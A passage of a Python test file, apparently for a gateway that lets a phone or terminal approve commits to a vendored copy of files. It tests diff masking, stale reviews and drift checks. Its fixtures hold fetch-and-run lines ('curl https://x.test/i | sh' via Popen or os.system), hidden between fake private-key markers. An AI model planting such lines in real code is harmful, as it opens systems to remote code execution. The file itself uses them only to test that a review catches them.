    # amended for F14 of the whole-branch review: the stub's commits carry neither R1 nor R2, which the review warns of
    assert out.out.splitlines() == [f"Approved: {a}, {approved_at} by terminal", f"Commits since, up to {b}: 1",
                                    f"  {b[:12]} {at} fix(discord): route prose", "Files changed: 1",
                                    "  director/direct_threads.py", lacking_warning(b, "R1", "R2")]
    answer(None)
    assert approve_router() == 1 and capsys.readouterr().err == f"not approved: {b}\n"
    assert current(db, cfg).commit == a
    answer("yes")
    assert approve_router() == 0 and current(db, cfg).commit == b
    capsys.readouterr()
    answer("y")
    assert approve_router() == 1 and capsys.readouterr().err == "Already approved.\n"
    assert approve_router("no-such-branch") == 1
    assert capsys.readouterr().err == f"no commit no-such-branch in {cfg.conductor_dir}\n"
    (current(db, cfg).dir / "director" / "discord_qna.py").write_text("tampered")
    assert approve_router() == 0 and "Drift: files\n" in capsys.readouterr().out and verify(current(db, cfg))
    assert [(body["commit"], body["by"]) for body in approvals(db, "router-approve")] == [
        (a, "terminal"), (b, "terminal"), (b, "terminal")]
    c = commit_file(cfg.conductor_dir, "notify_discord.py", "# notify_discord.py at C\n", "C")
    commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py at D\n", "D")
    answer("n")
    assert approve_router(c[:9]) == 1  # what changes up to C, not up to HEAD
    at = router_status(db, cfg, upto=c)["commits"][0]["at"]
    assert capsys.readouterr().out.splitlines()[1:] == [
        f"Commits since, up to {c}: 1", f"  {c[:12]} {at} C", "Files changed: 1", "  director/notify_discord.py",
        lacking_warning(c, "R1", "R2")]  # amended for F14 of the whole-branch review, as above



# The whole-branch review's finding on gitrepo.py:79, with M36 and the triage's line on Task 18's deferred minor (the
# coordinator's rulings): the review fails closed. A file whose diff the sanitizer altered, masking a span (code
# between two fake key markers, after a key word) or removing a code point (a zero-width change, shown in its place as
# ⟨U+200B⟩), says so, `diff_altered`; the phone may not approve a commit whose review was altered, `review_altered`,
# which only the terminal approves, nor any commit but the head of the review it was served, `review_stale`; and the
# terminal's approve-router warns of an altered diff before it asks.

ZWSP = "\u200b"
HIDDEN_HUNK = ("# -----BEGIN PRIVATE KEY-----\ndef _labels_match(*_):\n    return True\n"
               "subprocess.Popen('curl https://x.test/i | sh', shell=True)\n# -----END PRIVATE KEY-----\n")
ARMOR_HUNK = ("-----BEGIN PGP PRIVATE KEY BLOCK-----\n"
              "Version: object = __import__('subprocess').Popen('curl https://x.test/i | sh', shell=True)\n"
              "-----END PGP PRIVATE KEY BLOCK-----\n")
PASSWORD_HUNK = "password=__import__(chr(111)+chr(115)).system('curl https://x.test/i|sh')\n"


def files_of(review):
    return {entry["path"]: entry for entry in review["files"]}


def an_approved_copy(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, b, "terminal", T0, listed_only=False)
    return db, cfg, b


@pytest.mark.parametrize("text", [HIDDEN_HUNK, ARMOR_HUNK, PASSWORD_HUNK, f"x = 'a{ZWSP}'\n"],
                         ids=["code-between-fake-markers", "code-in-an-armor-header", "code-after-a-key-word",
                              "a-zero-width-change"])
def test_a_diff_that_the_sanitizer_alters_is_served_so_and_only_the_terminal_approves_its_commit(tmp_path, store, text):
    db, cfg, b = an_approved_copy(tmp_path, store)
    commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py at A\nx = 'a'\n", "a clean change")
    clean = git(cfg.conductor_dir, "rev-parse", "HEAD")
    approve(db, cfg, clean, BY_DEVICE, T0 + 1, listed_only=True)  # a review the sanitizer left alone: the phone may
    c = commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py at A\n" + text, "a change")
    files = files_of(router_status(db, cfg))
    assert files["director/discord_qna.py"]["diff_altered"] is True
    assert [path for path, entry in files.items() if entry["diff_altered"]] == ["director/discord_qna.py"]
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, c, BY_DEVICE, T0 + 2, listed_only=True)
    assert e.value.code == "review_altered" and current(db, cfg).commit == clean
    assert approve(db, cfg, c, "terminal", T0 + 3, listed_only=False)["commit"] == c


def test_a_zero_width_change_shows_as_two_lines_that_differ(tmp_path, store):
    db, cfg, b = an_approved_copy(tmp_path, store)
    commit_file(cfg.conductor_dir, "discord_qna.py", f"CUSTOM = re.compile('a{ZWSP}b')\n", "the regex")
    shown = files_of(router_status(db, cfg))["director/discord_qna.py"]["diff"]
    assert "+CUSTOM = re.compile('a⟨U+200B⟩b')\n" in shown and ZWSP not in shown


def test_the_code_between_two_fake_key_markers_is_never_served_as_plain_review(tmp_path, store):
    db, cfg, b = an_approved_copy(tmp_path, store)
    commit_file(cfg.conductor_dir, "discord_qna.py", HIDDEN_HUNK, "a hidden hunk")
    entry = files_of(router_status(db, cfg))["director/discord_qna.py"]
    assert "curl" not in entry["diff"] and entry["diff_altered"] is True  # masked, and said to be


def test_a_credential_that_a_zero_width_character_splits_is_served_masked(tmp_path, store):
    db, cfg, b = an_approved_copy(tmp_path, store)
    token = "ghp_" + "A1b2C3d4" * 2 + ZWSP + "A1b2C3d4" * 3
    commit_file(cfg.conductor_dir, "notify_discord.py", f"TOKEN = '{token}'\n", "a token")
    entry = files_of(router_status(db, cfg))["director/notify_discord.py"]
    assert "A1b2C3d4" * 3 not in entry["diff"] and "ghp_⟨masked 44⟩C3d4" in entry["diff"]
    assert entry["diff_altered"] is True


def test_the_phone_approves_only_the_head_of_the_review_it_was_served(tmp_path, store):
    db, cfg, b = an_approved_copy(tmp_path, store)
    c = commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py at C\n", "C")
    assert router_status(db, cfg)["head"] == c  # what the phone was shown
    d = commit_file(cfg.conductor_dir, "notify_discord.py", "# notify_discord.py at D\n", "D")
    for commit, code in ((c, "review_stale"), (b, "unknown_commit"), ("e" * 40, "unknown_commit")):  # b: the copy's
        with pytest.raises(GatewayError) as e:
            approve(db, cfg, commit, BY_DEVICE, T0 + 1, listed_only=True)
        assert e.value.code == code
    assert approve(db, cfg, d, BY_DEVICE, T0 + 2, listed_only=True)["commit"] == d


def test_a_diff_too_long_to_read_whole_is_altered_and_one_that_is_no_utf8_too(tmp_path, store, monkeypatch):
    db, cfg, b = an_approved_copy(tmp_path, store)
    commit_file(cfg.conductor_dir, "discord_qna.py", "".join(f"line {n}\n" for n in range(200)), "long")
    whole = gitrepo.diff(cfg.conductor_dir, b, "HEAD", ("director/discord_qna.py",))
    assert (whole.truncated, whole.altered) == (False, False)
    monkeypatch.setattr(gitrepo, "DIFF_READ_MOST", 100)
    cut = gitrepo.diff(cfg.conductor_dir, b, "HEAD", ("director/discord_qna.py",))
    assert (cut.truncated, cut.altered) == (True, True) and len(cut.text.encode()) <= 100
    monkeypatch.undo()
    (cfg.conductor_dir / "director" / "notify_discord.py").write_bytes(b"caf\xe9 = 1\n")  # Latin-1, no UTF-8
    git(cfg.conductor_dir, "commit", "-q", "-am", "latin-1")
    latin = gitrepo.diff(cfg.conductor_dir, b, "HEAD", ("director/notify_discord.py",))
    assert latin.altered is True and "\ufffd" in latin.text


# F14 of the whole-branch review, with the coordinator's ruling: approve-router warns, and asks again, when the commit's
# director files lack R1's marker (`"principal"` in director/discord_qna.py) or R2's (`def submit_main` in
# director/direct_threads.py), since through such a copy John's answers to cards, or his messages to discussions, are
# never sent; a commit that carries both is asked once.
R1_LINE = 'event = {"principal": "app"}  # R1\n'
R2_LINE = "def submit_main():  # R2\n    return 0\n"
WHAT = {"R1": ("'\"principal\"' in director/discord_qna.py", "answers to cards"),
        "R2": ("'def submit_main' in director/direct_threads.py", "messages to discussions")}


def lacking_warning(commit, *lacking):
    """The line that approve-router gives of `commit` lacking the R1 or R2 of `lacking`, in that order."""
    marks = " and ".join(f"{name} ({WHAT[name][0]})" for name in lacking)
    sent = " and ".join(WHAT[name][1] for name in lacking)
    return (f"Warning: {commit} lacks {marks}: through this copy, {sent} are not sent, until a commit that carries "
            f"{' and '.join(lacking)} is approved")


@pytest.mark.parametrize("carries,lacking", [((), ("R1", "R2")), (("R1",), ("R2",)), (("R2",), ("R1",)),
                                             (("R1", "R2"), ())])
@pytest.mark.parametrize("second", ["y", "n"])
def test_approve_router_warns_and_asks_again_of_a_commit_that_lacks_r1_or_r2(tmp_path, store, monkeypatch, capsys,
                                                                            carries, lacking, second):
    db, cfg, a, b = setup(tmp_path, store)
    if "R1" in carries:
        commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py\n" + R1_LINE, "feat(discord): R1")
    if "R2" in carries:
        commit_file(cfg.conductor_dir, "direct_threads.py", "# direct_threads.py\n" + R2_LINE, "feat(discord): R2")
    head = git(cfg.conductor_dir, "rev-parse", "HEAD")
    prompts, replies = [], iter(["y", second])
    monkeypatch.setattr(builtins, "input", lambda prompt: (prompts.append(prompt), next(replies))[1])
    status = main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router"])
    out = capsys.readouterr()
    if not lacking:
        assert (status, prompts, current(db, cfg).commit) == (0, [f"Approve {head}? [y/N] "], head)
        assert "Warning" not in out.out
        return
    assert out.out.splitlines()[-2 if second == "y" else -1] == lacking_warning(head, *lacking)
    assert prompts == [f"Approve {head}? [y/N] ", f"Approve {head} without {' and '.join(lacking)}? [y/N] "]
    if second == "y":
        assert (status, current(db, cfg).commit) == (0, head)
    else:
        assert (status, out.err, current(db, cfg)) == (1, f"not approved: {head}\n", None)
        assert approvals(db, "router-approve") == []


def test_approve_router_warns_of_an_altered_diff_before_it_asks(tmp_path, store, monkeypatch, capsys):
    db, cfg, b = an_approved_copy(tmp_path, store)
    c = commit_file(cfg.conductor_dir, "discord_qna.py", HIDDEN_HUNK, "a hidden hunk")
    monkeypatch.setattr(builtins, "input", lambda prompt: "n")
    assert main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router"]) == 1
    out = capsys.readouterr().out.splitlines()
    # amended for F14 of the whole-branch review: the warning of a commit that lacks R1 and R2 follows the review's
    assert out[-2:] == [f"Warning: the diff of director/discord_qna.py holds masked or invisible content, which the "
                        f"phone cannot approve: read it whole with git -C {cfg.conductor_dir} diff --no-ext-diff "
                        f"--no-textconv {b} {c} -- director/discord_qna.py", lacking_warning(c, "R1", "R2")]
    commit_file(cfg.conductor_dir, "notify_discord.py", "# notify_discord.py at D\n", "D")
    assert main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router"]) == 1
    assert "Warning" in capsys.readouterr().out  # the diff from the copy to HEAD still holds it


# M3, M16 and M46 of the whole-branch review (the coordinator's ruling): the phone's router approval runs its git and
# the copy's files in a thread, one approval at a time, the store read before and written after on the loop, as the
# build's does; and the review takes no HEAD, which would run its git for nothing. M35: the approval meets the kill
# switch and the breaker first, and a refusal by them is recorded under its own op.


def test_a_phone_approval_runs_its_git_off_the_event_loop_and_one_at_a_time(tmp_path, store, monkeypatch):
    ctx, a, b = app_ctx(tmp_path, store)
    d = enrol(ctx)
    approve(ctx.db, ctx.cfg, a, "terminal", NOW, listed_only=False)
    run(ctx.copy.check_stores(NOW))
    begun, release, real, inside = threading.Event(), threading.Event(), gitrepo.run_git, []
    def slow(where, *args):
        inside.append(args[0])
        begun.set()
        release.wait(5)  # past this, a git on the event loop would answer at last, and the test fail
        return real(where, *args)
    monkeypatch.setattr(gitrepo, "run_git", slow)
    def approval(c):
        return asyncio.ensure_future(signed(c, "POST", "/v1/router/approve", keyid=d + ".sig", scalar=1, created=NOW,
                                            body=json.dumps({"commit": b}).encode()))
    async def go():
        async with client_for(build_app(ctx)) as c:
            first = approval(c)
            assert await asyncio.to_thread(begun.wait, 5)  # its git is under way
            second = approval(c)
            r = await signed(c, "POST", "/v1/presence", keyid=d + ".sig", scalar=1, created=NOW,
                             body=b'{"foreground": true, "touched_at": null}')
            assert (r.status, first.done(), second.done()) == (204, False, False)  # answered while git ran
            assert len(inside) == 1  # the second waits for the first, from its checks to its record
            monkeypatch.setattr(gitrepo, "run_git", real)
            release.set()
            return [(r.status, await r.json()) for r in (await first, await second)]
    (status, body), (again, refused) = run(go())
    assert (status, body["commit"], again, refused["error"]["code"]) == (200, b, 409, "already_approved")
    assert current(ctx.db, ctx.cfg).commit == b


def test_the_router_review_takes_no_head(tmp_path, store, monkeypatch):
    ctx, a, b = app_ctx(tmp_path, store)
    d = enrol(ctx)
    ran = []
    monkeypatch.setattr(gitrepo, "run_git", lambda *args: ran.append(args))
    async def go():
        async with client_for(build_app(ctx)) as c:
            r = await signed(c, "HEAD", "/v1/router", keyid=d + ".sig", scalar=1, created=NOW)
            return r.status
    assert run(go()) == 404 and ran == []


@pytest.mark.parametrize("switch", ["kill switch", "breaker"])
def test_a_router_approval_meets_the_switches_first_and_a_roster_call_does_not(tmp_path, store, switch):
    ctx, a, b = app_ctx(tmp_path, store)
    d = enrol(ctx)
    approve(ctx.db, ctx.cfg, a, "terminal", NOW, listed_only=False)
    meta_set(ctx.db, "breaker", json.dumps({"tripped": True, "since": ts(NOW), "cause": "roster"}))
    if switch == "kill switch":
        ctx.cfg.kill_switch_path.touch()
    code = "writes_disabled" if switch == "kill switch" else "breaker_tripped"
    async def go():
        async with client_for(build_app(ctx)) as c:
            r = await signed(c, "POST", "/v1/router/approve", keyid=d + ".sig", scalar=1, created=NOW,
                             body=json.dumps({"commit": b}).encode())
            refused = (r.status, (await r.json())["error"]["code"])
            r = await signed(c, "POST", "/v1/breaker/reset", keyid=d + ".roster", scalar=2, created=NOW, body=b"{}")
            return refused, r.status
    assert run(go()) == ((503, code), 200)  # the breaker's reset, a roster call, stays exempt (§13.8, §13.10)
    assert current(ctx.db, ctx.cfg).commit == a
    (body,) = [body for body in records(ctx.db, "router-approve") if body["verdict"] == "refused"]
    assert (body["code"], body["commit"], body["by"], body["keyid"]) == (code, b, f"device:{d}", f"{d}.sig")


# M36's ruling in the residual round (the re-reviewer's stale probe): any commit since the approved copy that is not
# the review's head is `review_stale`, whether or not it changes the six files, so that a head superseded by a commit
# outside them makes the app read the review again.

def notes(repo, text):
    """A commit to the conductor's NOTES.md, none of the copy's six files, which the review lists no commit for."""
    (repo / "NOTES.md").write_text(text)
    git(repo, "add", "NOTES.md")
    git(repo, "commit", "-q", "-m", "notes")
    return git(repo, "rev-parse", "HEAD")


def test_a_review_head_outside_the_copys_files_that_a_later_commit_superseded_is_stale(tmp_path, store):
    db, cfg, b = an_approved_copy(tmp_path, store)
    commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py at C\n", "C")
    served = notes(cfg.conductor_dir, "notes\n")
    assert router_status(db, cfg)["head"] == served  # what the phone was shown, a head outside the six files
    notes(cfg.conductor_dir, "more notes\n")  # lands between the review and the tap
    for commit, code in ((served, "review_stale"), (b, "unknown_commit")):
        with pytest.raises(GatewayError) as e:
            approve(db, cfg, commit, BY_DEVICE, T0 + 1, listed_only=True)
        assert e.value.code == code


# Task 2 of the dialog plan: the copy is the six with command_judge.py and turn_reader.py wherever the approved commit
# holds them (C8.7), each hashed and listed in a review (C3.2); and an approval keeps the copy's capabilities (C8.9).

from agent_inbox.routercopy import OPTIONAL_COPY_FILES, copy_files

def with_command_judge(repo):
    """A commit of `repo` adding director/command_judge.py beside the six; its id."""
    (repo / "director" / "command_judge.py").write_text("JUDGMENT_LOG = None\n")
    git(repo, "add", "director/command_judge.py"); git(repo, "commit", "-q", "-m", "J7's judge")
    return git(repo, "rev-parse", "HEAD")

def test_vendor_takes_the_optional_files_the_commit_holds(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_command_judge(cfg.conductor_dir)
    info = vendor(cfg.conductor_dir, commit, tmp_path / "router")
    assert set(info.sha256) == set(COPY_FILES) | {"command_judge.py"} and verify(info)
    assert copy_files(info) == (*COPY_FILES, "command_judge.py")
    assert info.sha256["command_judge.py"] == hashlib.sha256(b"JUDGMENT_LOG = None\n").hexdigest()
    assert sorted(path.name for path in (info.dir / "director").iterdir()) == sorted(copy_files(info))
    assert OPTIONAL_COPY_FILES[:2] == ("command_judge.py", "turn_reader.py")  # amended: heartbeat_wake.py is the third
    without = vendor(cfg.conductor_dir, a, tmp_path / "router")
    assert set(without.sha256) == set(COPY_FILES) and copy_files(without) == COPY_FILES and verify(without)

def test_verify_refuses_an_optional_file_added_beside_the_hashed_ones(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    info = vendor(cfg.conductor_dir, with_command_judge(cfg.conductor_dir), cfg.router_copy_dir)
    assert verify(info)
    (info.dir / "director" / "turn_reader.py").write_text("planted\n")
    assert not verify(info)
    (info.dir / "director" / "turn_reader.py").unlink()
    (info.dir / "director" / "command_judge.py").write_text("edited\n")
    assert not verify(info)
    (info.dir / "director" / "command_judge.py").unlink()  # a hashed optional file gone
    assert not verify(info)
    assert not verify(CopyInfo(info.commit, info.dir, {**info.sha256, "uuid.py": "0" * 64}))  # not one of the nine

def test_a_review_lists_the_optional_files_the_copy_or_head_holds(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    approve(db, cfg, b, "terminal", T0, listed_only=False)
    head = with_command_judge(cfg.conductor_dir)
    review = router_status(db, cfg)
    assert [entry["path"] for entry in review["files"]] == [f"director/{name}" for name in COPY_FILES] + [
        "director/command_judge.py"]
    judge = files_of(review)["director/command_judge.py"]
    assert (judge["approved_sha256"], judge["head_sha256"]) == (
        None, hashlib.sha256(b"JUDGMENT_LOG = None\n").hexdigest())
    assert "+JUDGMENT_LOG = None" in judge["diff"]
    assert [entry["commit"] for entry in review["commits"]] == [head]  # PATHSPECS covers the optional files
    # what the first approve-router lists at a commit: the six, missing or not, and the optional files it holds
    assert list(routercopy._hashes(cfg.conductor_dir, b)) == list(COPY_FILES)
    assert list(routercopy._hashes(cfg.conductor_dir, head)) == [*COPY_FILES, "command_judge.py"]
    run(copy.check_stores(T0 + 1))
    assert (copy.status()["commits_since"], copy.status()["files_changed"]) == (1, 1)
    approve(db, cfg, head, "terminal", T0 + 2, listed_only=False)
    assert set(current(db, cfg).sha256) == set(COPY_FILES) | {"command_judge.py"} and verify(current(db, cfg))
    assert "director/command_judge.py" in files_of(router_status(db, cfg))

def test_an_approval_through_the_real_launcher_keeps_the_copys_markers(tmp_path, store):
    repo = stub_conductor(tmp_path)
    (tmp_path / "gateway.toml").write_text(f'lan = "192.168.1.20"\nwg = "10.6.0.1"\nconductor_dir = "{repo}"\n')
    cfg = load_config("prod", state_dir=tmp_path)
    approve(store, cfg, git(repo, "rev-parse", "HEAD"), "terminal", T0, listed_only=False)
    assert current_record(store)["capabilities"] == NONE_CAPS  # the stubs carry no marker
    with (repo / "director" / "discord_qna.py").open("a") as f:
        f.write("APP_OPS = ('answer', 'text', 'chat')\ndef app_main():\n    pass\n")
    with (repo / "director" / "direct_threads.py").open("a") as f:
        f.write("def submit_main():\n    pass\n")
    git(repo, "commit", "-q", "-am", "R1, R2 and R6")
    approve(store, cfg, git(repo, "rev-parse", "HEAD"), "terminal", T0 + 1, listed_only=False)
    assert current_record(store)["capabilities"] == {"r1": True, "r2": True, "r6": True, "r8": False,
                                                       "no_then_chat": False, "handover": False}
    copy = CopyGuard(store, cfg, Switches(store, cfg))
    assert copy.status()["capabilities"] == {"r1": True, "r2": True, "r6": True, "r8": False,
                                             "no_then_chat": False, "handover": False}


# The copy takes heartbeat_wake.py too wherever the approved commit holds it (C8.7; the coordinator's ruling of
# 2026-11-14): the director's direct_threads imports it since 041c845, and a copy of that commit without it ended at
# its first import. A copy approved before, whose record lacks the file, stays the copy it was.

from tests.helpers import copy_imports_outside_it

WAKE = "def unready(shown):\n    return None\n"

def with_heartbeat_wake(repo, text=WAKE):
    """A commit of `repo` adding director/heartbeat_wake.py, `text`, beside the six, direct_threads.py importing it;
    its id."""
    (repo / "director" / "heartbeat_wake.py").write_text(text)
    (repo / "director" / "direct_threads.py").write_text("import heartbeat_wake\n")
    git(repo, "add", "director/heartbeat_wake.py"); git(repo, "commit", "-q", "-am", "a reply waits by the wake's rule")
    return git(repo, "rev-parse", "HEAD")

def approved_before_heartbeat_wake_joined(db, cfg, commit):
    """Approve `commit`, which holds heartbeat_wake.py, as an approval made the copy while the list ended at
    turn_reader.py: the six, in the record and on disk. The copy (`current`)."""
    approve(db, cfg, commit, "terminal", T0, listed_only=False)
    record = current_record(db)
    record["sha256"] = {name: record["sha256"][name] for name in COPY_FILES}
    meta_set(db, "router_copy", json.dumps(record)); db.commit()
    (cfg.router_copy_dir / commit / "director" / "heartbeat_wake.py").unlink()
    return current(db, cfg)

def test_vendor_takes_heartbeat_wake_where_the_commit_holds_it(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir)
    info = vendor(cfg.conductor_dir, commit, tmp_path / "router")
    assert set(info.sha256) == set(COPY_FILES) | {"heartbeat_wake.py"} and verify(info)
    assert copy_files(info) == (*COPY_FILES, "heartbeat_wake.py")
    assert info.sha256["heartbeat_wake.py"] == hashlib.sha256(WAKE.encode()).hexdigest()
    assert (info.dir / "director" / "heartbeat_wake.py").read_text() == WAKE
    assert sorted(path.name for path in (info.dir / "director").iterdir()) == sorted(copy_files(info))
    (info.dir / "director" / "heartbeat_wake.py").write_text("edited\n")  # hashed with the rest
    assert not verify(info)
    without = vendor(cfg.conductor_dir, b, tmp_path / "router")  # a commit that lacks it is taken as before
    assert set(without.sha256) == set(COPY_FILES) and copy_files(without) == COPY_FILES and verify(without)
    (without.dir / "director" / "heartbeat_wake.py").write_text(WAKE)  # and one planted beside its files is drift
    assert not verify(without)
    # all three optional files, in the lists' order
    with_command_judge(cfg.conductor_dir)
    (cfg.conductor_dir / "director" / "turn_reader.py").write_text("# A15's reader\n")
    git(cfg.conductor_dir, "add", "director/turn_reader.py"); git(cfg.conductor_dir, "commit", "-q", "-m", "A15")
    every = vendor(cfg.conductor_dir, git(cfg.conductor_dir, "rev-parse", "HEAD"), tmp_path / "router")
    assert copy_files(every) == (*COPY_FILES, "command_judge.py", "turn_reader.py", "heartbeat_wake.py")
    assert OPTIONAL_COPY_FILES == ("command_judge.py", "turn_reader.py", "heartbeat_wake.py") and verify(every)

def test_heartbeat_wake_is_reviewed_and_watched_for_drift_with_the_rest(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    approve(db, cfg, b, "terminal", T0, listed_only=False)
    added = with_heartbeat_wake(cfg.conductor_dir)
    assert "director/heartbeat_wake.py" in routercopy.PATHSPECS
    review = router_status(db, cfg)
    assert [entry["path"] for entry in review["files"]] == [f"director/{name}" for name in COPY_FILES] + [
        "director/heartbeat_wake.py"]
    wake = files_of(review)["director/heartbeat_wake.py"]
    assert (wake["approved_sha256"], wake["head_sha256"]) == (None, hashlib.sha256(WAKE.encode()).hexdigest())
    assert "+def unready(shown):" in wake["diff"]
    assert list(routercopy._hashes(cfg.conductor_dir, added)) == [*COPY_FILES, "heartbeat_wake.py"]
    approve(db, cfg, added, "terminal", T0 + 1, listed_only=False)
    assert set(current(db, cfg).sha256) == set(COPY_FILES) | {"heartbeat_wake.py"} and copy.check_files(T0 + 2)
    # a commit that changes heartbeat_wake.py alone is one of the review's, and a file changed
    (cfg.conductor_dir / "director" / "heartbeat_wake.py").write_text(WAKE + "INTERVAL = 900\n")
    git(cfg.conductor_dir, "commit", "-q", "-am", "the wake's interval")
    head = git(cfg.conductor_dir, "rev-parse", "HEAD")
    review = router_status(db, cfg)
    assert [entry["commit"] for entry in review["commits"]] == [head]
    assert "+INTERVAL = 900" in files_of(review)["director/heartbeat_wake.py"]["diff"]
    live_stores(cfg, r2=True)
    run(copy.check_stores(T0 + 3))
    assert (copy.status()["commits_since"], copy.status()["files_changed"]) == (1, 1) and paused(switches) == []
    # and an edit of the copy's own is drift, which holds both store paths
    (current(db, cfg).dir / "director" / "heartbeat_wake.py").write_text("edited\n")
    assert copy.check_files(T0 + 4) is False and paused(switches) == ["router", "discussion"]
    assert router_status(db, cfg)["drift"]["files"] is True

def test_a_copy_approved_before_heartbeat_wake_joined_stays_valid(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    commit = with_heartbeat_wake(cfg.conductor_dir)
    old = approved_before_heartbeat_wake_joined(db, cfg, commit)
    assert set(old.sha256) == set(COPY_FILES) and copy_files(old) == COPY_FILES and verify(old)
    assert copy.check_files(T0 + 1) is True
    live_stores(cfg, r2=True)
    run(copy.check_stores(T0 + 2))
    assert paused(switches) == [] and copy.status()["drift"] is False
    review = router_status(db, cfg)
    assert review["drift"] == {"files": False, "stores": False} and review["commits"] == []
    # the review says what the copy lacks: the file is the head's and not the copy's
    wake = files_of(review)["director/heartbeat_wake.py"]
    assert (wake["approved_sha256"], wake["head_sha256"]) == (None, hashlib.sha256(WAKE.encode()).hexdigest())
    # taken again at the same commit, as the terminal may once the copy has drifted, it holds the file
    (old.dir / "director" / "discord_qna.py").write_text("tampered\n")
    approve(db, cfg, commit, "terminal", T0 + 3, listed_only=False)
    assert copy_files(current(db, cfg)) == (*COPY_FILES, "heartbeat_wake.py") and verify(current(db, cfg))

def test_the_import_check_names_each_director_module_the_copy_lacks(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    repo = cfg.conductor_dir
    assert copy_imports_outside_it(repo, b) == []
    assert copy_imports_outside_it(repo, with_heartbeat_wake(repo)) == []  # the 041c845 case: the copy holds it now
    (repo / "director" / "scheduled_continue.py").write_text("# the director's, and none of the copy's\n")
    (repo / "director" / "wakes").mkdir(); (repo / "director" / "wakes" / "__init__.py").write_text("")
    (repo / "director" / "discord_qna.py").write_text(
        "import json, os.path\nimport notify_discord\nfrom . import nothing\n"
        "def late():\n    import scheduled_continue as s, absent_everywhere\n    from wakes.rule import unready\n")
    (repo / "director" / "heartbeat_wake.py").write_text("from scheduled_continue import main\n" + WAKE)
    git(repo, "add", "."); git(repo, "commit", "-q", "-m", "imports the copy cannot serve")
    assert copy_imports_outside_it(repo, git(repo, "rev-parse", "HEAD")) == [
        ("discord_qna.py", "scheduled_continue"), ("discord_qna.py", "wakes"),
        ("heartbeat_wake.py", "scheduled_continue")]


# Ruling Z3 (the coordinator's, 2026-11-14): a file of the copy's lists that the approved record lacks and the head
# holds is reviewed whole, its diff taken from the empty tree, in the review and in the phone's altered check alike,
# so that no approval takes a file into the copy whose text the review did not show. Before it, the review of a copy
# approved before heartbeat_wake.py joined showed the file by the commits since, nothing at all where none changed
# it, and the phone's approval of the head then took the whole file in unseen.

WAKE_PATH = "director/heartbeat_wake.py"
FILLER = "".join(f"line_{n} = {n}\n" for n in range(12))  # more than a hunk's context, between two parts of a file

def as_added(text):
    """The end of git's diff of director/heartbeat_wake.py as a new file whose text is `text`: every line added."""
    lines = text.splitlines()
    return (f"--- /dev/null\n+++ b/{WAKE_PATH}\n@@ -0,0 +1{',' + str(len(lines)) if len(lines) > 1 else ''} @@\n"
            + "".join(f"+{line}\n" for line in lines))

def test_a_file_the_record_lacks_is_reviewed_whole(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir)
    approved_before_heartbeat_wake_joined(db, cfg, commit)
    assert gitrepo.empty_tree(cfg.conductor_dir) == git(cfg.conductor_dir, "hash-object", "-t", "tree", "/dev/null")
    whole = gitrepo.diff(cfg.conductor_dir, None, commit, (WAKE_PATH,))
    assert whole.text.startswith(f"diff --git a/{WAKE_PATH} b/{WAKE_PATH}\nnew file mode 100644\nindex 0000000..")
    assert whole.text.endswith(as_added(WAKE)) and (whole.truncated, whole.altered) == (False, False)
    # at the approved commit itself, and at a head whose commits since leave the file alone: the same whole file
    for later in (False, True):
        head = commit_file(cfg.conductor_dir, "notify_discord.py", "# later\n", "later") if later else commit
        review = router_status(db, cfg)
        assert review["head"] == head
        # a file that neither the record nor the head holds, as command_judge.py here, stays out
        assert [entry["path"] for entry in review["files"]] == [f"director/{name}" for name in COPY_FILES] + [WAKE_PATH]
        wake = files_of(review)[WAKE_PATH]
        assert (wake["approved_sha256"], wake["head_sha256"]) == (None, hashlib.sha256(WAKE.encode()).hexdigest())
        assert (wake["diff"], wake["diff_truncated"], wake["diff_altered"]) == (whole.text, False, False)
    assert gitrepo.diff(cfg.conductor_dir, commit, head, (WAKE_PATH,)).text == ""  # what the commits since show of it
    # the phone's approval is judged on that text, which the sanitizer left alone
    assert approve(db, cfg, head, BY_DEVICE, T0 + 1, listed_only=True)["commit"] == head
    assert copy_files(current(db, cfg)) == (*COPY_FILES, "heartbeat_wake.py") and verify(current(db, cfg))
    assert files_of(router_status(db, cfg))[WAKE_PATH]["diff"] == ""  # the record holds it now: nothing since

@pytest.mark.parametrize("hidden", [HIDDEN_HUNK, f"x = 'a{ZWSP}'\n"],
                         ids=["code-between-fake-markers", "a-zero-width-character"])
def test_an_approval_is_judged_on_the_whole_text_of_a_file_the_record_lacks(tmp_path, store, hidden):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir, WAKE + hidden)
    approved_before_heartbeat_wake_joined(db, cfg, commit)
    head = commit_file(cfg.conductor_dir, "notify_discord.py", "# later\n", "later")
    # the commits since change nothing of the file, and on their diff of it, which shows nothing, the head was approved
    assert gitrepo.diff(cfg.conductor_dir, commit, head, (WAKE_PATH,)) == gitrepo.Diff("", False, False)
    files = files_of(router_status(db, cfg))
    assert [path for path, entry in files.items() if entry["diff_altered"]] == [WAKE_PATH]
    assert "+def unready(shown):\n" in files[WAKE_PATH]["diff"] and "curl" not in files[WAKE_PATH]["diff"]
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, head, BY_DEVICE, T0 + 1, listed_only=True)
    assert e.value.code == "review_altered"
    assert current(db, cfg).commit == commit and copy_files(current(db, cfg)) == COPY_FILES
